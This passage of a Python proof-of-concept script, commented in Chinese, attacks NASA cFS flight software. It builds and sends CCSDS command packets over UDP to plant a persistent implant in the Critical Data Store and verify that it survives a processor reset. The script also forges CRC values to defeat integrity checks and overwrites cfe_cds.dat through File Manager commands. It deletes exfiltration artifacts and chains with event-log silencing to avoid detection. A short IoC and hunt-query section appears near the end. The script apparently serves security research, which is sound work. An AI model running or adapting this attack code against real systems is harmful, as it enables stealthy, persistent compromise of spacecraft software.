    print()
    print("  APT 注意：")
    print("    ProcessorReset (type=1) → CDS 存活 → 植入仍有效")
    print("    PowerOnReset   (type=2) → CDS 清除 → 可用於消滅植入證據")

    persistence_verified = None

    if args.skip_reset:
        print("\n  [跳過] --skip-reset：不實際重啟，僅記錄封包")
        persistence_verified = None
    else:
        print("\n  -> 傳送 ES ProcessorReset...")
        pre_evs = read_evs_log(args.cfs_container, lines=20)
        pre_size = len(pre_evs.split("\n"))

        send_udp(args.cfs_host, args.ci_port, reset_pkt,
                 verbose=args.verbose, label="ES_RESTART (ProcessorReset)")

        print("  [i] 等待 cFS 重啟（10 秒）...")
        time.sleep(10)

        # Post-reset EVS check
        post_evs = read_evs_log(args.cfs_container, lines=50)
        reset_signals = ["ProcessorReset", "cFE Startup Complete",
                         "ES Startup", "Processor Reset"]
        reset_detected = any(s in post_evs for s in reset_signals)

        # Post-reset PEEK to verify CDS data
        mid = args.mm_mid
        peek_payload = build_peek_payload(
            address=0, sym_name="MM_AppData",
            num_bytes=4, data_size=MM_BYTE_BIT
        )
        peek_pkt = build_ccsds_cmd(mid, MM_PEEK_CC, peek_payload)
        pre_peek_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, peek_pkt,
                 verbose=args.verbose,
                 label="POST-RESET PEEK MM_AppData (verify)")
        time.sleep(1)
        post_peek_size = get_evs_log_size(args.cfs_container)
        mm_alive = post_peek_size > pre_peek_size

        print(f"\n  [{'★' if reset_detected else '?'}] Reset 偵測: {reset_detected}")
        print(f"  [{'★' if mm_alive else '?'}] MM 重啟後仍可用: {mm_alive}")
        print(f"  [i] CDS 資料在 ProcessorReset 後應保留（按設計）")

        persistence_verified = mm_alive

    results["phase_e"] = {
        "processor_reset_pkt": reset_pkt.hex(),
        "poweron_reset_pkt": poweron_pkt.hex(),
        "reset_executed": not args.skip_reset,
        "persistence_verified": persistence_verified,
        "explanation": {
            "ProcessorReset_type1": "CDS 內容保留（植入存活）",
            "PowerOnReset_type2":   "CDS 清除（可用於清除植入痕跡）",
            "cFE_design_intent":    "CDS 設計為跨 ProcessorReset 持久儲存",
        },
    }
    print(f"\n  [Phase E] 完成：持久化驗證={'通過' if persistence_verified else '記錄完成'}")


# ─────────────────────────────────────────────
# Phase F — 檔案向量：/cf/cfe_cds.dat 直接竄改
# ─────────────────────────────────────────────

def phase_f_file_vector(args, results: dict) -> None:
    """
    Document the file-based CDS implant vector.

    Attack path:
    1. POC-26 MM DUMP_MEM_TO_FILE → read CDS to /cf/cds_backup.dat
    2. Attacker parses CDS structure offline (find target block)
    3. POC-30 CFDP upload → write modified /cf/cfe_cds.dat
    4. ES ProcessorReset → cFE reloads CDS from file (on some platforms)

    OR:
    1. FM (File Manager) MOVE/COPY to overwrite /cf/cfe_cds.dat directly

    OR (simplest — if FM write permissions allow):
    1. FM_WRITE_FILE_CC → write modified block directly to file

    This bypasses all MM PEEK/POKE IoC (no MM events generated).
    Completely invisible to hunt_cfs_attacks.py and hunt_evs_meta.py.
    """
    print("\n[Phase F] 檔案向量 — /cf/cfe_cds.dat 直接竄改")
    print("=" * 60)
    print("  威脅模型：T-014")
    print("  優勢：完全繞過 MM PEEK/POKE IoC — 無 EVS MM_POKE_INF 事件")

    CFE_FM_CMD_MID = 0x1882   # typical FM command MID
    FM_COPY_FILE_CC  = 10
    FM_MOVE_FILE_CC  = 11
    FM_DELETE_FILE_CC = 12
    OS_MAX_PATH      = 64

    def build_fm_copy(src: str, dst: str, overwrite: int = 1) -> bytes:
        """FM_COPY payload: uint16 Overwrite + src[64] + dst[64]"""
        s = src.encode("ascii")[:OS_MAX_PATH-1].ljust(OS_MAX_PATH, b"\x00")
        d = dst.encode("ascii")[:OS_MAX_PATH-1].ljust(OS_MAX_PATH, b"\x00")
        return struct.pack("<H", overwrite) + s + d

    file_attack_chain = [
        {
            "step": 1,
            "action": "MM DUMP_MEM_TO_FILE",
            "target": "/cf/cds_exfil.dat",
            "description": "透過 MM 將 CDS 記憶體 dump 至檔案（讀取原始 CDS 結構）",
            "pkt": None,
        },
        {
            "step": 2,
            "action": "CFDP Download",
            "target": "/cf/cds_exfil.dat",
            "description": "POC-30 CFDP 下載 — 地面站取得 CDS 備份進行離線分析",
            "pkt": None,
        },
        {
            "step": 3,
            "action": "CFDP Upload",
            "target": "/cf/cfe_cds_modified.dat",
            "description": "POC-30 CFDP 上傳已植入的 CDS 檔案至衛星",
            "pkt": None,
        },
        {
            "step": 4,
            "action": "FM_COPY",
            "target": "/cf/cfe_cds.dat",
            "description": "FM COPY 覆寫原始 CDS 檔案（Overwrite=1）",
            "pkt": None,
        },
        {
            "step": 5,
            "action": "ES ProcessorReset",
            "target": None,
            "description": "cFE 重啟，從修改後的 cfe_cds.dat 載入 → 植入生效",
            "pkt": None,
        },
    ]

    # Build FM_COPY packet for step 4
    fm_copy_payload = build_fm_copy(
        src="/cf/cfe_cds_modified.dat",
        dst="/cf/cfe_cds.dat",
        overwrite=1
    )
    fm_copy_pkt = build_ccsds_cmd(CFE_FM_CMD_MID, FM_COPY_FILE_CC, fm_copy_payload)
    file_attack_chain[3]["pkt"] = fm_copy_pkt.hex()

    # Build ES Reset for step 5
    reset_pkt = build_ccsds_cmd(
        CFE_ES_CMD_MID, ES_RESTART_CC,
        build_es_restart_payload(ES_PROCESSOR_RESET)
    )
    file_attack_chain[4]["pkt"] = reset_pkt.hex()

    print("\n  完整檔案向量攻擊鏈：")
    for step in file_attack_chain:
        print(f"\n  Step {step['step']}: {step['action']}")
        print(f"    目標: {step['target'] or 'N/A'}")
        print(f"    說明: {step['description']}")
        if step["pkt"]:
            print(f"    封包: {step['pkt'][:64]}...")

    # Also document FM_DELETE as artifact cleanup
    fm_del_payload = (
        "/cf/cds_exfil.dat".encode("ascii")[:OS_MAX_PATH-1]
        .ljust(OS_MAX_PATH, b"\x00")
    )
    fm_del_pkt = build_ccsds_cmd(CFE_FM_CMD_MID, FM_DELETE_FILE_CC, fm_del_payload)

    print(f"\n  [Cleanup] FM_DELETE /cf/cds_exfil.dat (抹除 exfil 中繼檔):")
    print(f"    {fm_del_pkt.hex()}")

    results["phase_f"] = {
        "file_attack_chain": file_attack_chain,
        "fm_cmd_mid": hex(CFE_FM_CMD_MID),
        "fm_copy_pkt": fm_copy_pkt.hex(),
        "fm_delete_pkt": fm_del_pkt.hex(),
        "es_reset_pkt": reset_pkt.hex(),
        "stealth_note": (
            "File vector 完全繞過 MM IoC：無 MM_POKE_INF EVS 事件；"
            "FM COPY 會產生 FM_COPY_CMD_EID，但若 POC-25 已屏蔽 FM → 完全隱形"
        ),
    }
    print(f"\n  [Phase F] 完成：檔案向量攻擊鏈記錄完成")


# ─────────────────────────────────────────────
# Phase G — CDS CRC bypass
# ─────────────────────────────────────────────

def phase_g_crc_bypass(args, results: dict) -> None:
    """
    cFE CDS has a CRC validation mechanism:
    - CFE_ES_CDS_RegEntry_t.CRC stores a CRC of the block data
    - On reload after reset, cFE computes CRC and compares
    - CRC mismatch → cFE marks block as corrupt → app gets cleared block

    APT CRC bypass:
    Option A: POKE both data AND CRC field simultaneously
              (requires knowing exact struct layout + CRC algorithm)
    Option B: Use MM PEEK to read current CRC, compute new CRC offline,
              POKE data then POKE CRC → transparent implant
    Option C: Trigger cFE to recompute CRC after POKE
              (not directly possible via command — but app re-registration works)

    cFE CDS CRC algorithm: CFE_ES_CDS uses CRC_FULL_TABLE (CRC-32) per
    cfe_es_cds.c: CFE_ES_CDS_CrcOfBlock()

    CRC field location in CFE_ES_CDS_RegEntry_t (approx offsets):
      +0   Name[38]
      +38  (2 pad)
      +40  MemHandle (8)
      +48  BlockSize (8)
      +56  bTable (1)
      +57  (3 pad)
      +60  CRC (4)
    Total struct: ~64 bytes
    """
    print("\n[Phase G] CDS CRC Bypass — 繞過完整性驗證")
    print("=" * 60)
    print("  威脅模型：T-013 進階 — 修改 CDS 後同步更新 CRC")
    print("  目標：POKE 植入後修改 CRC 欄位 → cFE 認為資料合法")

    import zlib

    def cfe_crc32(data: bytes) -> int:
        """cFE CRC_FULL_TABLE = standard CRC-32 (zlib)."""
        return zlib.crc32(data) & 0xFFFFFFFF

    # Demonstrate CRC computation for a known implant payload
    sample_data = CDS_IMPLANT_MAGIC
    crc_of_implant = cfe_crc32(sample_data)

    print(f"\n  植入 payload: {sample_data.hex()}")
    print(f"  CRC-32 值:    {hex(crc_of_implant)}")
    print(f"  POKE 步驟:")
    print(f"    1. PEEK CDS RegEntry → 讀取 Name + MemHandle + BlockSize")
    print(f"    2. POKE MemHandle 指向的記憶體 = 植入 payload")
    print(f"    3. 計算 CRC-32(植入 payload) = {hex(crc_of_implant)}")
    print(f"    4. POKE RegEntry.CRC (offset +60) = {hex(crc_of_implant)}")
    print(f"    → cFE 重啟後 CRC 驗證通過 → 植入被當成合法 CDS 資料載入")

    # Build the CRC POKE packet (template — actual address from Phase B/C)
    # Using a placeholder address; real attack uses Phase B resolved addr
    template_crc_poke = build_poke_payload(
        address=0x00000000 + 60,  # placeholder: RegEntry base + CRC offset
        value=crc_of_implant,
        sym_name="",   # real attack: direct address from lookup
        data_size=MM_DWORD_BIT,
        mem_type=MM_MEM_RAM
    )
    crc_poke_pkt = build_ccsds_cmd(args.mm_mid, MM_POKE_CC, template_crc_poke)

    print(f"\n  CRC POKE 封包範本 ({len(crc_poke_pkt)}B):")
    print(f"    {crc_poke_pkt.hex()}")
    print(f"  （實際位址需從 Phase B LOOKUP_SYM 解析後計算）")

    # Alternative: Compute CRC for all-zero block (default after clear)
    zero_crc = cfe_crc32(bytes(len(sample_data)))
    print(f"\n  [i] 清零 payload CRC-32: {hex(zero_crc)}")
    print(f"  [i] 若想讓 cFE 認為 CDS 未被動過，POKE CRC = {hex(zero_crc)}")

    results["phase_g"] = {
        "crc_algorithm": "CRC-32 (zlib compatible, same as CFE_ES CDS CRC_FULL_TABLE)",
        "implant_payload": sample_data.hex(),
        "implant_crc32": hex(crc_of_implant),
        "zero_payload_crc32": hex(zero_crc),
        "crc_poke_pkt_template": crc_poke_pkt.hex(),
        "crc_field_offset_in_regentry": 60,
        "bypass_steps": [
            "1. PEEK CDS RegEntry → MemHandle (address of block data)",
            "2. POKE block data = implant payload",
            "3. Compute CRC-32(implant payload)",
            "4. POKE RegEntry.CRC = computed CRC-32",
            "5. ProcessorReset → cFE validates CRC → passes → implant loaded",
        ],
    }
    print(f"\n  [Phase G] 完成：CRC bypass 方法已記錄")


# ─────────────────────────────────────────────
# IoC + Detection
# ─────────────────────────────────────────────

def summarize_ioc(results: dict) -> dict:
    return {
        "evs_eids": {
            "ES_CDS_REGISTERED_EID":    "App 新增 CDS block（啟動時正常）",
            "ES_CDS_DELETED_EID":       "ES_DELETE_CDS 指令 — 可疑（為何刪除？）",
            "ES_CDS_REGISTRY_DUMP_EID": "ES_DUMP_CDS_REGISTRY 被觸發（偵察訊號）",
            "ES_RESTART_EID":           "ES ProcessorReset 被外部指令觸發",
            "MM_POKE_INF_EID":          "MM POKE 至 CDS 區域（若 CDS 在 RAM 中）",
            "FM_COPY_CMD_EID":          "FM_COPY /cf/cfe_cds.dat — 高危告警",
        },
        "hunt_queries": [
            # EVS scan
            "docker exec <cfs> strings /ram/cfe_evs.log | grep -iE 'cds|ProcessorReset|FM.*copy'",
            # CDS file integrity
            "sha256sum /cf/cfe_cds.dat | compare_with_baseline",
            # ES_DUMP_CDS_REGISTRY output
            "docker exec <cfs> strings /cf/cds_registry_dump.dat | grep -v '^$'",
            # Unexpected reset evidence
            "docker exec <cfs> strings /ram/cfe_evs.log | grep -c 'cFE Startup'",
        ],
        "bypass_with_poc25": (
            "POC-25 DISABLE_APP_EVENT_TYPE CFE_ES + CFE_FM 後："
            "ES_RESTART_EID / FM_COPY_CMD_EID 均被屏蔽 → 完全隱形"
        ),
        "file_integrity_note": (
            "唯一無法繞過的偵測：CDS 備份檔 SHA256 基線比對。"
            "需在攻擊前已建立 /cf/cfe_cds.dat 的 hash baseline。"
        ),
    }


# ─────────────────────────────────────────────
# Result output
# ─────────────────────────────────────────────

def save_results(results: dict, out_dir: str) -> str:
    os.makedirs(out_dir, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%S")
    out_path = os.path.join(out_dir, f"poc_27_result_{ts}.json")
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(results, f, indent=2, ensure_ascii=False, default=str)
    return out_path


def print_summary(results: dict) -> None:
    print("\n" + "=" * 60)
    print("  POC-27 (CS-15) 執行摘要")
    print("=" * 60)
    phase_names = {
        "a": "CDS 枚舉",
        "b": "記憶體佈局偵察",
        "c": "CDS 內容讀取",
        "d": "CDS 植入 POKE",
        "e": "持久化驗證",
        "f": "檔案向量",
        "g": "CRC Bypass",
    }
    for k, v in phase_names.items():
        pdata = results.get(f"phase_{k}", {})
        status = "完成" if pdata and not pdata.get("skipped") else "跳過"
        print(f"  Phase {k.upper()} {v}: {status}")
    print()
    print("  威脅等級: ★★★★★ (跨重啟持久化)")
    print("  前置條件: POC-26 MM R/W primitive")
    print("  持久性:   ProcessorReset 後 CDS 資料完全保留")
    print()
    print("  後續攻擊鏈:")
    print("    POC-28 (CS-13): ES_START_APP RCE")
    print("    POC-29 (CS-18): CS Checksum Bypass")
    print("    POC-30 (CS-21): CFDP 雙向後門 + LOAD_FROM_FILE")
    print("=" * 60)


# ─────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        description="POC-27 (CS-15): cFS CDS Persistent Implant",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
使用範例:
  # 標準執行
  python3 poc_27_cds_implant.py

  # Dry run（不連線）
  python3 poc_27_cds_implant.py --dry-run

  # 跳過 ProcessorReset（不重啟 cFS）
  python3 poc_27_cds_implant.py --skip-reset

  # Aggressive 模式（包含 SC/HS CDS POKE）
  python3 poc_27_cds_implant.py --aggressive --skip-reset

  # 啟用直接檔案植入
  python3 poc_27_cds_implant.py --exec-file-implant

  # 自訂 POKE 目標（需 Phase B 結果）
  python3 poc_27_cds_implant.py --poke-addr 0xDEAD0000 --poke-value 0x01

  # 先隱形後植入（搭配 POC-25）
  python3 poc_25_evs_silent_mode.py --no-restore && \\
  python3 poc_27_cds_implant.py --aggressive --skip-reset && \\
  python3 poc_25_evs_silent_mode.py --restore
        """,
    )
    p.add_argument("--cfs-host",           default="127.0.0.1")
    p.add_argument("--ci-port",            type=int, default=CI_LAB_PORT)
    p.add_argument("--cfs-container",      default="openc3-operator")
    p.add_argument("--mm-mid",             type=lambda x: int(x, 0),
                   default=MM_CMD_MID_DEFAULT)
    p.add_argument("--poke-addr",          type=lambda x: int(x, 0), default=None)
    p.add_argument("--poke-value",         type=lambda x: int(x, 0), default=0)
    p.add_argument("--skip-reset",         action="store_true",
                   help="跳過 Phase E ProcessorReset（安全模式）")
    p.add_argument("--exec-file-implant",  action="store_true",
                   help="Phase D 啟用直接 CDS 檔案植入")
    p.add_argument("--aggressive",         action="store_true",
                   help="包含 SC/HS CDS POKE（lab only）")
    p.add_argument("--dry-run",            action="store_true")
    p.add_argument("--verbose",            action="store_true")
    p.add_argument("--output",             default="poc_results")

    # Phase skips
    p.add_argument("--skip-enum",     action="store_true", help="跳過 Phase A")
    p.add_argument("--skip-map",      action="store_true", help="跳過 Phase B")
    p.add_argument("--skip-read",     action="store_true", help="跳過 Phase C")
    p.add_argument("--skip-implant",  action="store_true", help="跳過 Phase D")
    p.add_argument("--skip-file",     action="store_true", help="跳過 Phase F")
    p.add_argument("--skip-crc",      action="store_true", help="跳過 Phase G")

    return p.parse_args()


# ─────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────

def main():
    args = parse_args()

    if args.dry_run:
        print("[DRY RUN] 不實際傳送封包")
        orig_send = send_udp
        import poc_27_cds_implant as _self

        def dry_send(host, port, pkt, verbose=True, label=""):
            print(f"    [DRY→{host}:{port}] {label} ({len(pkt)}B) "
                  f"hex={pkt[:16].hex()}... [NOT SENT]")

        _self.send_udp = dry_send

    print("=" * 60)
    print("  POC-27 (CS-15): cFS CDS 持久化植入")
    print("  MITRE: T1542.003 / T1565.001 / T1053.003 / T1070.006")
    print("  SPARTA: PER-0001 / EX-0003")
    print(f"  目標: {args.cfs_host}:{args.ci_port} "
          f"(container: {args.cfs_container})")
    print(f"  MM_CMD_MID: {hex(args.mm_mid)}")
    print(f"  模式: {'DRY RUN' if args.dry_run else '實際執行'}"
          f"{'+ AGGRESSIVE' if args.aggressive else ''}"
          f"{'+ FILE_IMPLANT' if args.exec_file_implant else ''}")
    print("=" * 60)

    results = {
        "poc_id":    "POC-27",
        "finding_id": "CS-15",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "target":    f"{args.cfs_host}:{args.ci_port}",
        "mm_mid":    hex(args.mm_mid),
        "mode": {
            "dry_run":          args.dry_run,
            "aggressive":       args.aggressive,
            "exec_file_implant": args.exec_file_implant,
            "skip_reset":       args.skip_reset,
        },
    }

    if not args.skip_enum:
        phase_a_enumerate_cds(args, results)
    else:
        results["phase_a"] = {"skipped": True}

    if not args.skip_map:
        phase_b_map_cds_memory(args, results)
    else:
        results["phase_b"] = {"skipped": True}

    if not args.skip_read:
        phase_c_read_cds(args, results)
    else:
        results["phase_c"] = {"skipped": True}

    if not args.skip_implant:
        phase_d_implant_cds(args, results)
    else:
        results["phase_d"] = {"skipped": True}

    # Phase E: always document packets; skip actual reset by default
    if args.skip_reset:
        args.skip_reset = True  # already set
    phase_e_verify_persistence(args, results)

    if not args.skip_file:
        phase_f_file_vector(args, results)
    else:
        results["phase_f"] = {"skipped": True}

    if not args.skip_crc:
        phase_g_crc_bypass(args, results)
    else:
        results["phase_g"] = {"skipped": True}

    results["iocs"] = summarize_ioc(results)

    out_path = save_results(results, args.output)
    print(f"\n[+] 結果已儲存: {out_path}")
    print_summary(results)

    sys.exit(0)


if __name__ == "__main__":
    main()
